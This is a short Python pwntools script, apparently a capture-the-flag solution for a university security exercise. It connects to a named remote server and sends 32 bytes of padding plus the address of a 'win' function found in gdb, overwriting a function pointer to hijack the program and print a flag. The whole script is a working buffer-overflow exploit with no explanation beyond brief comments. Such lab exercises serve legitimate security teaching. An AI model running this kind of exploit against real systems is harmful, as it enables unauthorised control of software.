"""
information from gdb ./functions

pwndbg> print win
$4 = {void ()} 0x80486f1 <win>
"""

from pwn import *

SERVER = "mustard.stt.rnl.tecnico.ulisboa.pt"
PORT = 25153

# Connect to the server
conn = remote(SERVER, PORT)

win_addr = 0x80486f1

# Build payload
# buffer is 32 bytes, then comes fp
padding = b'A' * 32
payload = padding + p32(win_addr)

# Send the payload
conn.sendline(payload)

# Receive the flag
print(conn.recvall())